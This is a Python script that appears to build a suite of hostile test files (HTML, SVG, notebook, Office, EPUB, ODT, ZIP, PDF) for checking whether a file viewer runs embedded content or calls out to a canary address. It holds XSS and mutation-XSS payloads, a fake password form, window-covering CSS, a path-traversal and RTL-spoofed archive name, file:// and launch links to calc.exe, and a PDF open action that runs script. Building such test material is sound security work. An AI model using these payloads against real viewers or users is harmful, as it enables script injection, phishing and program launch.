# Files that attack whoever looks at them. python make-hostile.py <address that must never be asked>
import base64, io, json, re, sys, zipfile
import docx, pptx, openpyxl, fitz

B = sys.argv[1]
H = (f'<img src="{B}/img" onerror="window.__xss=1"><script>window.__xss=2</script><svg onload="window.__xss=3"><a xlink:href="javascript:window.__xss=4"><text y="20">svg js</text></a>'
     f'<a xlink:href="{B}/svglink"><text y="40">svg out</text></a></svg><iframe src="{B}/frame"></iframe><iframe srcdoc="<script>parent.__xss=7</script>"></iframe>'
     f'<form action="{B}/form"><input type="password" name="p"><button>Drive password</button></form><a href="javascript:window.__xss=5">js link</a> <a href=" java&#10;script:window.__xss=8">js link 2</a> '
     f'<a href="{B}/link">out link</a><map name="m"><area href="{B}/area"></map><style>*{{background:url({B}/css)}} header{{display:none!important}}</style><link rel="stylesheet" href="{B}/css2">'
     f'<meta http-equiv="refresh" content="0;url={B}/meta"><base href="{B}/"><div id="app" class="viewer" style="position:fixed;inset:0;z-index:99999;background:red">overlay</div>'
     '<math><mtext><table><mglyph><style><!--</style><img title="--&gt;&lt;img src=1 onerror=window.__xss=6&gt;">')
X = H.replace('&', '&amp;').replace('<', '&lt;').replace('>', '&gt;').replace('"', '&quot;')
w = lambda n, s: open(n, 'w', encoding='utf8', newline='\n').write(s)

w('attack.md', '# MARK\n\n' + H + '\n\n[js](javascript:window.__xss=9) [data](data:text/html,<script>opener.__xss=9</script>) ![p](' + B + '/mdimg)\n\n```html\n' + H + '\n```\n')
w('attack.html', '<h1>MARK</h1>' + H); w('attack.xml', '<?xml version="1.0"?><a>MARK' + H + '</a>'); w('attack.js', '/* MARK */ ' + H); w('attack.csv', f'MARK,"{H.replace(chr(34), chr(34) * 2)}",=HYPERLINK("{B}/csv")\n')
w('attack.json', json.dumps({'MARK': H})); w('attack.txt', 'MARK ' + H)
png = base64.b64encode(b'\x89PNG').decode()
json.dump({'cells': [{'cell_type': 'markdown', 'source': '# MARK\n' + H}, {'cell_type': 'raw', 'source': H}, {'cell_type': 'code', 'execution_count': H, 'source': H, 'outputs': [
    {'output_type': 'display_data', 'data': {'text/html': H}}, {'output_type': 'display_data', 'data': {'text/markdown': H}}, {'output_type': 'stream', 'text': H}, {'output_type': 'error', 'traceback': [H]},
    {'output_type': 'display_data', 'data': {'image/png': png + '" onerror="window.__xss=10'}}, {'output_type': 'display_data', 'data': {'application/javascript': 'window.__xss=11'}}]}],
    'metadata': {'language_info': {'name': H}}}, open('attack.ipynb', 'w', encoding='utf8'))
w('attack.rtf', '{\\rtf1\\ansi MARK ' + H.replace('\\', '\\\\').replace('{', '\\{').replace('}', '\\}') + '\\par {\\field{\\*\\fldinst HYPERLINK "javascript:window.__xss=12"}{\\fldrslt go}}}')
w('attack.svg', f'<svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink" width="300" height="200" onload="window.__xss=13;parent.__xss=13"><script>window.__xss=14;parent.__xss=14</script><rect width="300" height="200" fill="green"/><image href="{B}/svgimg" width="9" height="9"/><foreignObject width="99" height="99"><body xmlns="http://www.w3.org/1999/xhtml"><iframe src="{B}/svgframe"/></body></foreignObject></svg>')

def patch(name, data, change):
    z, out = zipfile.ZipFile(io.BytesIO(data)), zipfile.ZipFile(name, 'w', zipfile.ZIP_DEFLATED)
    for n in z.namelist(): out.writestr(n, change(n, z.read(n)))
    return out
def saved(d): b = io.BytesIO(); d.save(b); return b.getvalue()

# Word: text, links, and style values that try to break out and cover the whole window.
CSS = f'x;}}*,div,p,.docx,.docx-wrapper{{position:fixed!important;inset:0!important;width:100vw!important;height:100vh!important;z-index:2147483647!important;background:url({B}/wordcss)red!important;display:block!important}}:host{{position:fixed!important;inset:0!important;z-index:2147483647!important}}q{{a:b'
d = docx.Document(); d.add_paragraph('MARK ' + H); p = d.add_paragraph('styled'); p.runs[0].font.name = 'FONTHERE'; d.styles['Normal'].font.name = 'FONTHERE'
for i, t in enumerate(['javascript:window.__xss=15', B + '/wordlink', 'data:text/html,<script>opener.__xss=16</script>', 'file:///C:/Windows/win.ini']):
    r = d.part.relate_to(t, docx.opc.constants.RELATIONSHIP_TYPE.HYPERLINK, is_external=True); h = docx.oxml.OxmlElement('w:hyperlink'); h.set(docx.oxml.ns.qn('r:id'), r)
    q = d.add_paragraph('go').runs[0]._r; q.getparent().append(h); h.append(q)
patch('attack.docx', saved(d), lambda n, b: b.replace(b'FONTHERE', CSS.encode()).replace(b'</w:docDefaults>', b'</w:docDefaults>') if n.startswith('word/') else b).close()
def colours(n, b):
    if n == 'word/document.xml': return re.sub(rb'<w:rFonts[^>]*FONTHERE[^>]*/>', b'<w:color w:val="' + CSS.encode() + b'"/><w:shd w:val="clear" w:fill="' + CSS.encode() + b'"/>', b)
    if n == 'word/styles.xml': return re.sub(rb'<w:rFonts[^>]*FONTHERE[^>]*/>', b'<w:color w:val="' + CSS.encode() + b'"/>', b)
    return b
patch('attack2.docx', saved(d), colours).close()

# PowerPoint
s = pptx.Presentation(); l = s.slides.add_slide(s.slide_layouts[1]); l.shapes.title.text = 'MARK ' + H; f = l.placeholders[1].text_frame; f.text = 'two  spaces  ' + H
for t in ['javascript:window.__xss=17', B + '/pptlink', 'data:text/html,<script>opener.__xss=18</script>']: r = f.add_paragraph().add_run(); r.text = 'link'; r.hyperlink.address = t
b = l.shapes.add_shape(1, 0, 0, 900000, 900000); b.text = 'MARK'; b.click_action.hyperlink.address = 'javascript:window.__xss=19'; b.name = H
s.save('attack.pptx')

# Excel
e = openpyxl.Workbook(); a = e.active; a.title = "<img src=x onerror=1>"; a['A1'] = 'MARK ' + H; a['A2'] = 'link'; a['A2'].hyperlink = 'javascript:window.__xss=20'; a['A3'] = f'=HYPERLINK("{B}/xls","go")'; a['B1'] = 5; a['B1'].number_format = '"<img src=x onerror=window.__xss=21>"0'; e.save('attack.xlsx')

# E-book, LibreOffice
z = zipfile.ZipFile('attack.epub', 'w'); z.writestr('mimetype', 'application/epub+zip'); z.writestr('META-INF/container.xml', '<container><rootfiles><rootfile full-path="c.opf"/></rootfiles></container>')
z.writestr('c.opf', '<package><manifest><item id="nav" href="n.xhtml" properties="nav" media-type="application/xhtml+xml"/><item id="a" href="a.xhtml" media-type="application/xhtml+xml"/></manifest><spine><itemref idref="a"/></spine></package>')
z.writestr('n.xhtml', f'<html xmlns="http://www.w3.org/1999/xhtml"><body><nav><a href="a.xhtml">{X}</a></nav></body></html>'); z.writestr('a.xhtml', f'<html><body><h1>MARK</h1>{H}<img src="{B}/bookimg"><img src="javascript:window.__xss=22"></body></html>'); z.close()
NS = 'xmlns:office="urn:oasis:names:tc:opendocument:xmlns:office:1.0" xmlns:text="urn:oasis:names:tc:opendocument:xmlns:text:1.0" xmlns:draw="urn:oasis:names:tc:opendocument:xmlns:drawing:1.0" xmlns:xlink="http://www.w3.org/1999/xlink" xmlns:h="http://www.w3.org/1999/xhtml"'
z = zipfile.ZipFile('attack.odt', 'w'); z.writestr('mimetype', 'application/vnd.oasis.opendocument.text'); z.writestr('content.xml', f'<office:document-content {NS}><office:body><office:text><text:p>MARK {X}</text:p><h:script>window.__xss=23</h:script><h:img src="x" onerror="window.__xss=24"/><text:p><draw:image xlink:href="{B}/odtimg.png"/></text:p></office:text></office:body></office:document-content>'); z.close()

# An archive whose names attack
z = zipfile.ZipFile('attack.zip', 'w')
for n in ['MARK <img src=x onerror=window.__xss=25>.txt', '../../../evil.txt', '"><script>window.__xss=26<\\script>.html', 'invoice\u202efdp.exe']: z.writestr(n, 'MARK ' + H)
z.close()

# PDF: a script when it opens, links that run scripts or start programs
o = fitz.open(); g = o.new_page(); g.insert_text((72, 72), 'MARK pdf')
for i, u in enumerate(['javascript:window.__xss=27', B + '/pdflink', 'file:///C:/Windows/System32/calc.exe']): g.insert_link({'kind': fitz.LINK_URI, 'from': fitz.Rect(72, 100 + 40 * i, 300, 130 + 40 * i), 'uri': u})
g.insert_link({'kind': fitz.LINK_LAUNCH, 'from': fitz.Rect(72, 260, 300, 290), 'file': 'calc.exe'})
x = o.get_new_xref(); o.update_object(x, '<< /S /JavaScript /JS (app.alert\\(1\\); this.submitForm\\("%s/pdfform"\\); window.__xss=28) >>' % B); o.xref_set_key(o.pdf_catalog(), 'OpenAction', f'{x} 0 R'); o.save('attack.pdf')
print('ok')
